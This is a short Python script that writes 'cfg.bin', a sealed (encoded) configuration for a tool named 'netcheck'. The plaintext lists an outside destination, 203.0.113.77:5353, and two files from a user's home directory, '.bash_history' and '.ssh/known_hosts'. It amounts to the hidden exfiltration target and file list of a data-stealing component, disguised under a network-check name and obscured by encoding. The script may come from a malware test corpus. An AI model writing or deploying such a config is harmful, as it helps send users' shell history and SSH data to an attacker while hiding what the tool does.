"""Writes cfg.bin, netcheck's sealed destination and file list, into OUT.

    python3 gen.py OUT"""
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[4] / "lib" / "go"))
from seal import seal  # noqa: E402

PLAIN = "203.0.113.77:5353\n.bash_history\n.ssh/known_hosts\n"

if __name__ == "__main__":
    (Path(sys.argv[1]) / "cfg.bin").write_bytes(seal(PLAIN.encode(), "nc", "39", "probe"))
